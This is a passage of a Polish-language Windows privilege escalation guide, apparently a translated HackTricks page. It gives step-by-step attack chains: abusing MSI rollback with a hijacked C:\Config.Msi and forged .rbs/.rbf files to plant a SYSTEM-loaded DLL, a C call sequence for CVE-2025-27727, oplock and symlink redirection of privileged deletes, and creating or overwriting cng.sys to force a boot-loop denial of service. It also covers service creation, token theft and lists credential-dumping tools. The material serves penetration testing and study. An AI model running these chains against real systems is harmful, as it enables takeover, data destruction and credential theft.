Połącz wyzwalacz WNF z opisaną poniżej [substytucją za pomocą oplocka, punktu połączenia i dowiązania symbolicznego Object Managera](#from-folder-contents-delete-to-system-eop): oplock wstrzymuje procedurę czyszczenia po wybraniu przez nią prawidłowego elementu potomnego, a następnie podmieniany jest zapisywalny katalog nadrzędny, tak aby wznowione uprzywilejowane usuwanie rozwiązywało ścieżkę przez `\RPC Control` do chronionego celu. W łańcuchu Recall doprowadziło to do usunięcia przez SYSTEM elementu `C:\Config.Msi`, wymaganego przez opisaną technikę wycofywania MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Zagnieżdżone elementy potomne omijają płytkie poprawki punktów ponownej analizy

Samo sprawdzenie katalogu głównego kontrolowanego przez atakującego i jego bezpośredniego elementu potomnego nie zabezpiecza przed rekurencyjnym usuwaniem opartym na ścieżce. Pozostaw sprawdzone obiekty bez zmian i przenieś podmianę punktu połączenia/oplocka do dodatkowego elementu potomnego; `IFileOperation::DeleteItem` ostatecznie dotrze do nieweryfikowanego elementu potomnego i podąży za jego nowym celem. CVE-2026-20941 powstało dokładnie w wyniku takiej niekompletnej poprawki: pierwsza poprawka Recall weryfikowała `UKP` i katalog o nazwie w formacie GUID, ale zachowała poprzednią operację rekurencyjnego usuwania.<sup>[[43]](#references)</sup>

Bezpieczny wzorzec polega na otwieraniu **każdego elementu potomnego** względem już zaufanego uchwytu katalogu, uzyskaniu i zweryfikowaniu ostatecznej rozwiązanej ścieżki/obiektu oraz zastosowaniu dyspozycji usunięcia do zweryfikowanego uchwytu. Nie sprawdzaj prefiksu, a następnie nie wracaj do rekurencyjnego usuwania opartego na ścieżce. Podczas przeglądu poprawki sprawdź też struktury w rzeczywistym miejscu wywołania: w tym przypadku inspekcja w czasie wykonywania struktury `OBJECT_ATTRIBUTES` w `NtCreateFile` wykazała niepusty `RootDirectory` i względną nazwę `{GUID}\\secure_file.lock`, co podważyło mylący wynik dekompilacji sugerujący istnienie drugiego prymitywu `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Od dowolnego usuwania/przenoszenia/zmiany nazwy folderu do podniesienia uprawnień do SYSTEM

Technika opisana [**w tym wpisie na blogu**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) wraz z kodem exploita [**dostępnym tutaj**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Atak zasadniczo polega na nadużyciu funkcji wycofywania zmian Instalatora Windows w celu zastąpienia legalnych plików złośliwymi podczas procesu odinstalowywania. W tym celu atakujący musi utworzyć **złośliwy instalator MSI** , który posłuży do przejęcia folderu `C:\Config.Msi`, który później będzie używany przez Instalator Windows do przechowywania plików wycofywania zmian podczas odinstalowywania innych pakietów MSI, przy czym pliki wycofywania zmian zostaną zmodyfikowane tak, aby zawierały złośliwy ładunek.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Wstrzyknięcie ścieżki czyszczenia COM Instalatora Windows (CVE-2025-27727)

Klient z niskimi uprawnieniami może uzyskać dostęp do usługi SYSTEM `msiexec.exe` za pośrednictwem obiektu COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Analiza wsteczna pozwoliła zidentyfikować odpowiednie wywołania `IMsiServer`: `MsiBeginTransactionW` pod przesunięciem vtable `0xA0`, `SetEEUIDirectoryAndFilter` pod `0xC8` oraz `CleanupTempPackages` pod `0x50`. Nazwy i przesunięcia ustalono w drodze analizy wstecznej i mogą się różnić między kompilacjami.<sup>[[41]](#references)</sup>

W przypadku użytkownika niebędącego administratorem funkcja `SetEEUIDirectoryAndFilter` dokonuje personifikacji wywołującego tylko podczas otwierania podanej ścieżki z flagami `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` i `FILE_FLAG_OPEN_REPARSE_POINT`. Dowodzi to, że wywołujący może usunąć katalog i że punkt ponownej analizy nie zostanie podążony, ale **nie** wiąże sprawdzonego obiektu pliku z późniejszym czyszczeniem ani nie dowodzi, że utworzył go Instalator Windows.<sup>[[41]](#references)</sup>

Po wywołaniu `MsiBeginTransactionW` funkcja `SetEEUIDirectoryAndFilter` rejestruje ścieżkę jako folder, niezależnie od argumentu filtra przekazanego przez wywołującego. Usługa zapisuje nazwaną wartość `REG_DWORD` pod `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: nazwą wartości jest ścieżka kontrolowana przez wywołującego, a dane `0x00000002` oznaczają flagę folderu. Następnie `CleanupTempPackages(NULL, FALSE)` bezpośrednio rozpoczyna czyszczenie. Proces roboczy z podwyższonymi uprawnieniami wylicza wartości rejestru i przekazuje wpisy folderów do rekurencyjnej funkcji `FDeleteFolder` bez weryfikowania pochodzenia ścieżki. Jeśli zwykłe usunięcie się nie powiedzie, kod wywołuje również `LockdownPath`, czyści atrybuty pliku i ponawia próbę.<sup>[[41]](#references)</sup>

Minimalna sekwencja wywołań odtworzona na podstawie `msi.dll` wygląda następująco:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Przydatnym prymitywem jest ponowne użycie ścieżki, a nie przekierowanie przez punkt połączenia. Zarejestruj utworzony przez atakującego folder `C:\Config.Msi`, usuń go i poczekaj, aż Instalator Windows utworzy ponownie tę samą ścieżkę z chronionymi danymi wycofywania zmian. Czyszczenie ufa nieaktualnej nazwie `TempPackages` i usuwa nowy katalog jako SYSTEM. Pozwala to ominąć zabezpieczenie, które miały zapewniać `FILE_FLAG_OPEN_REPARSE_POINT` i mechanizm ograniczający zaufanie do przekierowań, ponieważ nie jest wymagany żaden punkt ponownej analizy.<sup>[[41]](#references)</sup>

Ten prymityw usuwania pasuje do opisanej poniżej sekwencji wycofywania zmian: zachowaj odrębny wpis `Installer\Folders`, usuń chroniony folder `C:\Config.Msi`, utwórz go ponownie z NULL DACL i zachowaj uchwyt z uprawnieniem `WRITE_DAC`, zanim instalator zaostrzy listę DACL. Wcześniej otwarty uchwyt może przywrócić luźną listę DACL za pomocą `NtSetSecurityObject`, po czym wygenerowany plik `.rbs` można podmienić przed wznowieniem wycofywania zmian.<sup>[[41]](#references)</sup>

Firma Microsoft naprawiła tę ścieżkę, uniemożliwiając metodzie `CMsiTransaction::SetEEUIDirectoryAndFilter` wywołanie `ScheduleFileOrFolderDelete`, gdy włączona jest nowa flaga funkcji. Wywołanie COM nadal może zwrócić powodzenie, ale nie umieszcza już ścieżki kontrolowanej przez atakującego w `TempPackages`. Zainstaluj kwietniowe aktualizacje zabezpieczeń systemu Windows z 2025 r., zamiast traktować pomyślny zwrot metody jako test zastosowania poprawki.<sup>[[41]](#references)[[42]](#references)</sup>

Opisana technika przebiega następująco:

1. **Etap 1 – Przygotowanie do przejęcia (pozostaw `C:\Config.Msi` pusty)**

- Krok 1: Zainstaluj pakiet MSI
    - Utwórz plik `.msi`, który instaluje nieszkodliwy plik (np. `dummy.txt`) w folderze z prawem zapisu (`TARGETDIR`).
    - Oznacz instalator jako **„zgodny z UAC”**, aby **użytkownik bez uprawnień administratora** mógł go uruchomić.
    - Po instalacji pozostaw otwarty **uchwyt** do pliku.

- Krok 2: Rozpocznij odinstalowywanie
    - Odinstaluj ten sam pakiet `.msi`.
    - Proces odinstalowywania zaczyna przenosić pliki do `C:\Config.Msi` i zmieniać ich nazwy na pliki `.rbf` (kopie zapasowe do przywracania).
    - **Odpytywać otwarty uchwyt pliku** za pomocą `GetFinalPathNameByHandle`, aby wykryć, kiedy plik stanie się `C:\Config.Msi\<random>.rbf`.

- Krok 3: Synchronizacja niestandardowa
    - Pakiet `.msi` zawiera **niestandardową akcję odinstalowywania (`SyncOnRbfWritten`)** , która:
        - Sygnalizuje zapisanie pliku `.rbf`.
        - Następnie **czeka** na inne zdarzenie, zanim będzie kontynuować odinstalowywanie.

- Krok 4: Zablokuj usuwanie pliku `.rbf`
    - Po otrzymaniu sygnału **otwórz plik `.rbf`** bez `FILE_SHARE_DELETE` — dzięki temu **nie będzie można go usunąć**.
    - Następnie **odeślij sygnał** , aby odinstalowywanie mogło się zakończyć.
    - Instalator Windows nie może usunąć pliku `.rbf`, a ponieważ nie może usunąć całej zawartości, **folder `C:\Config.Msi` nie zostaje usunięty**.

- Krok 5: Ręcznie usuń plik `.rbf`
    - Ty (atakujący) ręcznie usuwasz plik `.rbf`.
    - Teraz **folder `C:\Config.Msi` jest pusty** i gotowy do przejęcia.

> W tym momencie **wywołaj lukę umożliwiającą usunięcie dowolnego folderu na poziomie SYSTEM** , aby usunąć `C:\Config.Msi`.

2. **Etap 2 – Zastępowanie skryptów przywracania złośliwymi skryptami**

- Krok 6: Odtwórz folder `C:\Config.Msi` ze słabymi listami ACL
    - Samodzielnie odtwórz folder `C:\Config.Msi`.
    - Ustaw **słabe listy DACL** (np. Everyone:F) i **pozostaw otwarty uchwyt** z uprawnieniem `WRITE_DAC`.

- Krok 7: Uruchom instalację ponownie
    - Zainstaluj ponownie plik `.msi`, podając:
        - `TARGETDIR`: lokalizacja z prawem zapisu.
        - `ERROROUT`: zmienna wywołująca wymuszone niepowodzenie.
    - Ta instalacja zostanie ponownie użyta do wywołania **wycofania zmian** , które odczytuje pliki `.rbs` i `.rbf`.

- Krok 8: Monitoruj pliki `.rbs`
    - Użyj funkcji `ReadDirectoryChangesW`, aby monitorować katalog `C:\Config.Msi`, aż pojawi się nowy plik `.rbs`.
    - Zapisz jego nazwę.

- Krok 9: Synchronizacja przed wycofaniem zmian
    - Plik `.msi` zawiera **niestandardową akcję instalacji (`SyncBeforeRollback`)** , która:
        - Sygnalizuje zdarzenie po utworzeniu pliku `.rbs`.
        - Następnie **czeka** przed kontynuowaniem.

- Krok 10: Ponownie zastosuj słabe listy ACL
    - Po odebraniu zdarzenia `.rbs created`:
        - Instalator Windows **ponownie stosuje silne listy ACL** do katalogu `C:\Config.Msi`.
        - Ponieważ jednak nadal masz otwarty uchwyt z uprawnieniem `WRITE_DAC`, możesz ponownie **zastosować słabe listy ACL** .

> Listy ACL są **egzekwowane tylko przy otwieraniu uchwytu**, więc nadal możesz zapisywać w tym katalogu.

- Krok 11: Umieść fałszywe pliki `.rbs` i `.rbf`
    - Zastąp plik `.rbs` **fałszywym skryptem wycofywania zmian** , który każe systemowi Windows:
        - Przywrócić plik `.rbf` (złośliwą bibliotekę DLL) w **uprzywilejowanej lokalizacji** (np. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Umieścić fałszywy plik `.rbf` zawierający **złośliwą bibliotekę DLL z ładunkiem działającym na poziomie SYSTEM**.

- Krok 12: Wywołaj wycofanie zmian
    - Zasygnalizuj zdarzenie synchronizacji, aby instalator wznowił działanie.
    - **Działanie niestandardowe typu 19 (`ErrorOut`)** jest skonfigurowane tak, aby **celowo przerwać instalację** w znanym punkcie.
    - Powoduje to **rozpoczęcie wycofywania zmian**.

- Krok 13: SYSTEM instaluje bibliotekę DLL
    - Instalator Windows:
        - Odczytuje Twój złośliwy plik `.rbs`.
        - Kopiuje Twoją bibliotekę DLL `.rbf` do lokalizacji docelowej.
    - Masz teraz **złośliwą bibliotekę DLL w ścieżce, z której ładuje ją SYSTEM**.

- Ostatni krok: wykonanie kodu SYSTEM
    - Uruchom zaufany **automatycznie podwyższający uprawnienia plik binarny** (np. `osk.exe`), który ładuje przejętą przez Ciebie bibliotekę DLL.
    - **Gotowe**: Twój kod zostaje wykonany **z uprawnieniami SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Od dowolnego usuwania/przenoszenia/zmieniania nazw plików do eskalacji uprawnień SYSTEM

Główna technika wycofywania MSI (opisana wcześniej) zakłada, że możesz usunąć **cały folder** (np. `C:\Config.Msi`). Co jednak, jeśli luka pozwala Ci tylko na **dowolne usuwanie plików** ?

Możesz wykorzystać **wewnętrzne mechanizmy NTFS**: każdy folder ma ukryty alternatywny strumień danych o nazwie:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Ten strumień przechowuje **metadane indeksu** folderu.

Jeśli więc **usuniesz strumień `::$INDEX_ALLOCATION`** folderu, NTFS **usuwa cały folder** z systemu plików.

Możesz to zrobić za pomocą standardowych interfejsów API do usuwania plików, takich jak:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Mimo że wywołujesz interfejs API do usuwania *pliku* , **usuwa on sam folder**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Od usuwania zawartości folderu do eskalacji uprawnień SYSTEM
Co jeśli Twoja funkcja podstawowa nie pozwala usuwać dowolnych plików/folderów, ale **pozwala usuwać zawartość folderu kontrolowanego przez atakującego**?

1. Krok 1: Przygotuj folder-przynętę i plik
- Utwórz: `C:\temp\folder1`
- W nim: `C:\temp\folder1\file1.txt`

2. Krok 2: Załóż **oplock** na `file1.txt`
- Oplock **wstrzymuje wykonanie** , gdy uprzywilejowany proces próbuje usunąć `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Krok 3: Uruchom proces SYSTEM (np. `SilentCleanup`)
- Proces skanuje foldery (np. `%TEMP%`) i próbuje usunąć ich zawartość.
- Gdy dotrze do `file1.txt`, **oplock zostaje uruchomiony** i przekazuje sterowanie do funkcji zwrotnej.

4. Krok 4: W funkcji zwrotnej oplock — przekierowanie usuwania

- Opcja A: Przenieś `file1.txt` w inne miejsce
    - Spowoduje to opróżnienie `folder1` bez naruszania oplock.
    - Nie usuwaj bezpośrednio `file1.txt` — spowodowałoby to przedwczesne zwolnienie oplock.

- Opcja B: Przekształć `folder1` w **junction**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Opcja C: Utwórz **dowiązanie symboliczne** w `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Wskazuje to wewnętrzny strumień NTFS przechowujący metadane folderu — jego usunięcie powoduje usunięcie folderu.

5. Krok 5: Zwolnij oplock
- Proces SYSTEM wznawia działanie i próbuje usunąć `file1.txt`.
- Jednak teraz, z powodu junction i dowiązania symbolicznego, tak naprawdę usuwa:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Wynik**: `C:\Config.Msi` zostaje usunięty przez SYSTEM.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Od utworzenia dowolnego folderu do trwałej odmowy usługi

Wykorzystaj prymityw umożliwiający **utworzenie dowolnego folderu jako SYSTEM/admin** — nawet jeśli **nie możesz zapisywać plików** ani **ustawiać słabych uprawnień**.

Utwórz **folder** (nie plik) o nazwie **krytycznego sterownika systemu Windows**, np.:
```
C:\Windows\System32\cng.sys
```

- Ta ścieżka zwykle odpowiada sterownikowi trybu jądra `cng.sys`.
- Jeśli **utworzysz go wcześniej jako folder**, system Windows nie będzie mógł załadować właściwego sterownika podczas rozruchu.
- Następnie system Windows próbuje załadować `cng.sys` podczas rozruchu.
- Widząc folder, **nie może odnaleźć właściwego sterownika** i **ulega awarii lub zatrzymuje rozruch**.
- **Nie ma mechanizmu awaryjnego** ani **możliwości odzyskania systemu** bez zewnętrznej interwencji (np. naprawy rozruchu lub dostępu do dysku).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Od uprzywilejowanych ścieżek logów/kopii zapasowych i dowiązań symbolicznych OM do nadpisania dowolnego pliku / odmowy rozruchu

Gdy **uprzywilejowana usługa** zapisuje logi/eksporty w ścieżce odczytanej z **zapisywalnej konfiguracji**, przekieruj tę ścieżkę za pomocą **dowiązań symbolicznych Object Manager i punktów montowania NTFS** , aby zmienić uprzywilejowany zapis w dowolne nadpisanie (nawet **bez** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Wymagania**
- Plik konfiguracyjny przechowujący ścieżkę docelową jest zapisywalny przez atakującego (np. `%ProgramData%\...\.ini`).
- Możliwość utworzenia punktu instalacji w `\RPC Control` oraz dowiązania symbolicznego do pliku OM (James Forshaw [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Uprzywilejowana operacja zapisująca pod tą ścieżką (dziennik, eksport, raport).

**Przykładowy łańcuch**
1. Odczytaj konfigurację, aby ustalić uprzywilejowaną lokalizację dziennika, np. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` w `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Przekieruj ścieżkę bez uprawnień administratora:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Poczekaj, aż uprzywilejowany komponent zapisze dziennik (np. administrator wybiera opcję „wyślij testowy SMS”). Zapis trafi teraz do `C:\Windows\System32\cng.sys`.
4. Sprawdź nadpisany plik docelowy (analizatorem szesnastkowym/PE), aby potwierdzić uszkodzenie; ponowne uruchomienie wymusza załadowanie przez system Windows zmodyfikowanej ścieżki sterownika → **DoS w pętli rozruchowej**. Można to uogólnić na dowolny chroniony plik, który uprzywilejowana usługa otworzy do zapisu.

> Plik `cng.sys` jest zwykle ładowany z `C:\Windows\System32\drivers\cng.sys`, ale jeśli jego kopia znajduje się w `C:\Windows\System32\cng.sys`, system może najpierw spróbować załadować właśnie ją, co czyni ten plik niezawodnym celem DoS dla uszkodzonych danych.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Od wysokiego poziomu integralności do SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Nowa usługa**

Jeśli proces działa już na wysokim poziomie integralności, **droga do SYSTEM** może być prosta — wystarczy **utworzyć i uruchomić nową usługę**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Tworząc plik binarny usługi, upewnij się, że jest to prawidłowa usługa albo że plik binarny szybko wykonuje niezbędne działania, ponieważ zostanie zakończony po 20 sekundach, jeśli nie będzie prawidłową usługą.

### AlwaysInstallElevated

Z procesu o wysokim poziomie integralności możesz spróbować **włączyć wpisy rejestru AlwaysInstallElevated** , a następnie **zainstalować** powłokę zwrotną za pomocą pakietu _**.msi**_ .\
[Więcej informacji o powiązanych kluczach rejestru i sposobie instalacji pakietu _.msi_ znajdziesz tutaj.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Wysoki poziom integralności + uprawnienie SeImpersonate do SYSTEM

**Możesz** [**znaleźć tutaj kod**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Od SeDebug + SeImpersonate do pełnych uprawnień tokenu

Jeśli masz te uprawnienia tokenu (prawdopodobnie znajdziesz je w procesie o wysokim poziomie integralności), będziesz w stanie **otworzyć niemal dowolny proces** (z wyjątkiem procesów chronionych) za pomocą uprawnienia SeDebug, **skopiować token** procesu i utworzyć **dowolny proces z tym tokenem**.\
Korzystając z tej techniki, zazwyczaj **wybiera się dowolny proces działający jako SYSTEM ze wszystkimi uprawnieniami tokenu** (_tak, można znaleźć procesy SYSTEM bez wszystkich uprawnień tokenu_).\
**Możesz znaleźć** [**tutaj przykład kodu realizującego proponowaną technikę**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Nazwane potoki**

Ta technika jest używana przez meterpretera do eskalacji uprawnień w `getsystem`. Technika polega na **utworzeniu potoku, a następnie utworzeniu lub wykorzystaniu usługi do zapisu w tym potoku**. Następnie **serwer** , który utworzył potok, korzystając z uprawnienia **`SeImpersonate`** , będzie mógł **podszyć się pod token** klienta potoku (usługi), uzyskując uprawnienia SYSTEM.\
Jeśli chcesz [**dowiedzieć się więcej o nazwanych potokach, przeczytaj ten materiał**](#named-pipe-client-impersonation).\
Jeśli chcesz zobaczyć przykład [**przejścia z wysokiego poziomu integralności do Systemu przy użyciu nazwanych potoków, przeczytaj ten materiał**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Przechwytywanie bibliotek DLL

Jeśli uda ci się **przechwycić bibliotekę DLL** **ładowaną** przez **proces** działający jako **SYSTEM** , będziesz mieć możliwość wykonania dowolnego kodu z tymi uprawnieniami. Dlatego przechwytywanie bibliotek DLL również przydaje się w tego rodzaju eskalacji uprawnień, a ponadto jest znacznie **łatwiejsze do przeprowadzenia z procesu o wysokim poziomie integralności** , ponieważ ma on **uprawnienia do zapisu** w folderach używanych do ładowania bibliotek DLL.\
**Możesz** [**dowiedzieć się więcej o przejmowaniu bibliotek DLL tutaj**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Od Administratora lub Network Service do System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Od LOCAL SERVICE lub NETWORK SERVICE do pełnych uprawnień

**Przeczytaj:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Więcej pomocy

[Statyczne pliki binarne Impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Przydatne narzędzia

**Najlepsze narzędzie do wyszukiwania wektorów lokalnej eskalacji uprawnień w systemie Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Wyszukuje błędne konfiguracje i poufne pliki (**[**sprawdź tutaj**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Wykryto.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Sprawdź możliwe błędne konfiguracje i zbierz informacje (**[**sprawdź tutaj**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Wyszukuje błędne konfiguracje**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Wyodrębnia zapisane informacje o sesjach PuTTY, WinSCP, SuperPuTTY, FileZilla i RDP. Użyj parametru -Thorough lokalnie.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Wyodrębnia poświadczenia z Menedżera poświadczeń. Wykryto.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Rozpylanie zebranych haseł w domenie**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh to narzędzie PowerShell do podszywania się pod ADIDNS/LLMNR/mDNS oraz ataków typu man-in-the-middle.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Podstawowe rozpoznanie systemu Windows pod kątem eskalacji uprawnień**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Wyszukiwanie znanych luk umożliwiających eskalację uprawnień (PRZESTARZAŁE, zastąpione przez Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Kontrole lokalne **(wymagane uprawnienia administratora)**

**Plik wykonywalny**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Wyszukiwanie znanych luk umożliwiających eskalację uprawnień (należy skompilować za pomocą Visual Studio) ([**wersja wstępnie skompilowana**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Wyszukuje błędne konfiguracje na hoście (bardziej narzędzie do zbierania informacji niż eskalacji uprawnień) (wymaga kompilacji) ([**wstępnie skompilowana**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Wyodrębnia dane uwierzytelniające z wielu programów (w serwisie GitHub dostępny jest wstępnie skompilowany plik EXE)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- Port PowerUp do C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Wykrywa błędne konfiguracje (w serwisie GitHub dostępny jest wstępnie skompilowany plik wykonywalny). Nie jest zalecany. Działa nieprawidłowo w systemie Win10.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Wykrywa możliwe błędne konfiguracje (plik EXE z Pythona). Nie jest zalecany. Działa nieprawidłowo w systemie Win10.

**Plik wsadowy**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Narzędzie utworzone na podstawie tego wpisu (do prawidłowego działania nie wymaga accesschk, ale może go używać).

**Lokalne**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Odczytuje wynik polecenia **systeminfo** i rekomenduje działające exploity (lokalny skrypt w Pythonie)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Odczytuje wynik polecenia **systeminfo** i rekomenduje działające exploity (lokalny skrypt w Pythonie)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Projekt należy skompilować przy użyciu odpowiedniej wersji .NET ([zobacz tutaj](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Aby sprawdzić wersję .NET zainstalowaną na hoście ofiary, możesz wykonać:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Podstawy eskalacji uprawnień w systemie Windows](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Eskalacja uprawnień przez wykorzystanie słabych uprawnień do folderów](http://www.greyhathacker.net/?p=738)
- [3] [Eskalacja uprawnień w systemie Windows — ściągawka](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop – warsztaty lokalnego podnoszenia uprawnień w Windows / Linux](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 – ataki na Windows: AT to nowa czerń (Rob Fuller i Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Podnoszenie uprawnień – Windows – kompletny przewodnik OSCP](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows – podnoszenie uprawnień – PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Przewodnik po podnoszeniu uprawnień w Windows](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Lista kontrolna podnoszenia uprawnień w Windows](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Podnoszenie uprawnień w Windows](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Metody podnoszenia uprawnień w Windows dla pentesterów](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: phishing z użyciem makra VBA w Wordzie przez SMTP → odszyfrowanie danych logowania hMailServer → Veeam CVE-2023-27532 do poziomu SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: wyciek przez format string + przepełnienie bufora stosu → ROP z VirtualAlloc (RCE) i kradzież tokenu jądra](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – W pogoni za Srebrnym Lisem: kot i mysz w cieniu jądra](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – Luka w systemie plików z podwyższonymi uprawnieniami w systemie SCADA](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Narzędzia do testowania dowiązań symbolicznych – użycie CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [Powrót do przeszłości. Nadużywanie dowiązań symbolicznych w Windows](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [Pożegnanie z RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
